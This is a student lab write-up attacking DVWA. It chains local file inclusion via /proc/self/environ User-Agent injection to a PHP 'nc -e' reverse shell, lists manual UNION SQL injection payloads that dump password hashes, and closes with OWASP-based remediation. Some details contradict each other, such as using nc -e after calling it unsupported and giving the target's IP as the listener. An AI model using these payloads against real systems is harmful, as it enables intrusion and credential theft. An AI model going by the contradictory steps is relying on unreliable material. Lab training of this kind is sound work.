**ASSIGNMENT: 07**

**TRAINED BY: MR. WASEEM ABBAS KHAN**

**SUBMITTED BY: MEHAK ZAHRA**

**COHORT: PSEB-CYBER-ISB-02**

**DEADLINE: 21<sup>st</sup> NOVEMBER, 2026**

**TASK: 1 (File Inclusion & SQL Injection)**

1.  Document the chain from the empty parameter to a working shell.
    Explain the error-message step (what path it reveals). Include one
    reverse shell that works on current Kali and say in one line why nc
    -e does not. ***(LFI to RCE)***

- <u>Path</u>:
  “http://192.168.100.3/dvwa/vulnerabilities/fi/?page=../../../etc/passwd”.

- The traverse is possible from this path, it means LFI is confirmed.

<img src="./media/image1.png" style="width:6.5in;height:2.76458in" />

- <u>Path</u>: “http://192.168.100.3/dvwa/vulnerabilities/fi/?page=”.

- The parameter is empty now. It shows the warning which reveals the
  full file path i.e. “**/var/www/dvwa/vulnerabilities/fi/index.php”**

<img src="./media/image2.png" style="width:6.5in;height:2.88056in" />

- <u>Path</u>:
  “http://192.168.100.3/dvwa/vulnerabilities/fi/?page=../../../../../etc/passwd”

- It shows all the users, paths and all other data of the file.

<img src="./media/image3.png" style="width:6.5in;height:2.85694in" />

We read some other files on the server with paths:

1.  /etc/passwd

2.  ../etc/passwd

3.  ../../etc.passwd

4.  ../../../etc/passwd

5.  ../../../../etc/passwd

And among all thes only “/etc/passwd” showed the details of the file.

<img src="./media/image4.png" style="width:6.5in;height:2.86042in" />

- Now the path is:
  “http://192.168.100.3/dvwa/vulnerabilities/fi/?page=../../../../../proc/self/environ”
  which showed all the details and data of the target. This means we can
  get the remote access.

<img src="./media/image5.png" style="width:6.5in;height:2.73472in" />

- Now open burp browser to intercept the request in burp. Send the
  request to repeater to make changes and observe them.

<img src="./media/image6.png" style="width:6.5in;height:2.89028in" />

- First applying the small php script to check if it works or not.
  Change the user-agent from “Mozilla/5.0 (X11; Linux x86_64)
  AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36”
  to “\<?phpinfo();?\>”

- From the image below, it can be seen that it works.

<img src="./media/image7.png" style="width:6.5in;height:2.89028in" />

- As shown, the php is working. So now, to get remote access, we first
  need to start the netcat listener.

<img src="./media/image8.png" style="width:6.5in;height:0.34931in" />

- Now the PHP Script: “ \<?php passthru("nc -e /bin/sh 192.168.100.3
  8888");?\>”, which run successfully and hence we get the remote
  access.

<img src="./media/image9.png" style="width:6.5in;height:2.90069in" />

- Now make these changes in actual request and forward it. The browser
  is now showing the gained remote access.

<img src="./media/image10.png" style="width:6.5in;height:2.89722in" />

- Now upgrading shell to interactive shell.

<img src="./media/image11.png" style="width:6.5in;height:2.89097in" />

As we can see from above image that

\> python3 -c 'import pty; pty.spawn("/bin/bash")'

Didn’t work so we used

\> python -c 'import pty; pty.spawn("/bin/bash")'

Which gave us upgraded shell.

- Modern Kali's netcat does not support the -e option for security
  reasons. So, Bash or Python is used instead to create a reverse shell.

  ------------------------------------------------------------------------

------------------------------------------------------------------------

2.  On DVWA SQL Injection, do a manual UNION extraction from quote to
    dumped password hashes. No sqlmap. Show every payload and its
    response. ***(Manual SQLi)***

- At security level = low, a single quote “ ’ ” used as payload is
  giving an error.

<img src="./media/image12.png" style="width:6.5in;height:2.89722in" />

- Now try one by one queries to check the number of columns in the
  query.

- <u>Query 1</u>: “ 1' ORDER BY 1 \# ”

<img src="./media/image13.png" style="width:6.5in;height:2.88333in" />

- <u>Query 2</u>: “ 1' ORDER BY 2 \# ”

<img src="./media/image14.png" style="width:6.5in;height:2.85694in" />

- <u>Query 3</u>: “ 1' ORDER BY 3 \# ”

- Now at this query, it showed an error which means there are only two
  columns present.

<img src="./media/image15.png" style="width:6.5in;height:2.88681in" />

- Now we have to check that both the columns could display text or not.

- From the image below, it can be seen the payload run successfully
  which means both columns display results and we can extract
  information from them.

- <u>Payload</u>: “ 1' UNION SELECT 'test1','test2' \# ”

<img src="./media/image16.png" style="width:6.5in;height:2.8875in" />

- Now we have to extract database information.

- <u>Payload</u>: “ 1' UNION SELECT database(), 'test' \# ”

- From the image below, it can be seen that the name of the database is
  “dvwa”.

<img src="./media/image17.png" style="width:6.5in;height:2.88056in" />

- Now we have to check the users information of this database.

- <u>Payload</u>: “ 1' UNION SELECT table_name, 'test' FROM
  information_schema.tables WHERE table_schema='dvwa' \# ”

- As shown in the image below, there are 2 tables in this database

1.  Guestbook

2.  Users

<img src="./media/image18.png" style="width:6.5in;height:2.8875in" />

- Now our concern is with the “users” table because in it, this table
  has usernames and password hashes.

- <u>Payload</u>: “ 1' UNION SELECT user, password FROM users \# ”

- This payload showed the results in separate rows.

<img src="./media/image19.png" style="width:6.5in;height:2.90069in" />

- <u>Payload</u>: “ 1' UNION SELECT GROUP_CONCAT(user),
  GROUP_CONCAT(password) FROM users \# ”

- This payload showed the results in a single row. “GROUP_CONCAT()”
  function combined multiple values into one comma-separated result.

<img src="./media/image20.png" style="width:6.5in;height:2.88889in" />

Final Results:

| Total No. of columns | 2 |
|:--:|:--:|
| Columns that display results | 2 |
| Database name | dvwa |
| Total No. of tables in database | 2 (guestbook, users) |
| Usernames and password hashes | Successfully retrieved from the users table using UNION and GROUP_CONCAT() |

------------------------------------------------------------------------

3.  One short page: fix for file inclusion vs fix for SQL injection, and
    why an allowlist beats a blocklist in both. ***(Remediation)***

## **Fix for File Inclusion (LFI)**

To prevent LFI, user input should not be used directly in file paths.
The application should use a fixed list (allowlist) of approved files
and only include files from that list. This prevents attackers from
accessing other files on the server. \[1\]

## **Fix for SQL Injection**

To prevent SQL Injection, use parameterized queries instead of directly
adding user input to SQL queries. This keeps user input separate from
SQL commands and prevents it from changing the query. Input validation
should also be used as an extra layer of protection. \[2\]

## **Why Allowlist is Better than Blocklist**

An allowlist only accepts approved files or values and rejects
everything else. A blocklist only blocks known unwanted inputs. A
blocklist can be bypassed because attackers may use different inputs
that are not included in the blocked list. An allowlist is better
because it only accepts predefined and approved choices. \[3\]

For LFI, an allowlist restricts which files can be included. For SQL
Injection, parameterized queries provide the main protection, while an
allowlist can restrict choices such as table names and sort options.
\[1\] \[2\]

## **Conclusion**

Both LFI and SQL Injection happen when untrusted user input is not
handled safely. Using an allowlist for file inclusion and parameterized
queries for SQL Injection helps protect the application. A Web
Application Firewall (WAF) can provide extra protection but it cannot
replace these fixes.

------------------------------------------------------------------------

# **References**

| \[1\] | "OWASP Foundation," \[Online\]. Available: https://cheatsheetseries.owasp.org/cheatsheets/Path_Traversal_Prevention_Cheat_Sheet.html. |
|----|----|
| \[2\] | "OWASP Foundation," \[Online\]. Available: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html. |
| \[3\] | "OWASP Foundation," \[Online\]. Available: https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html. |

------------------------------------------------------------------------
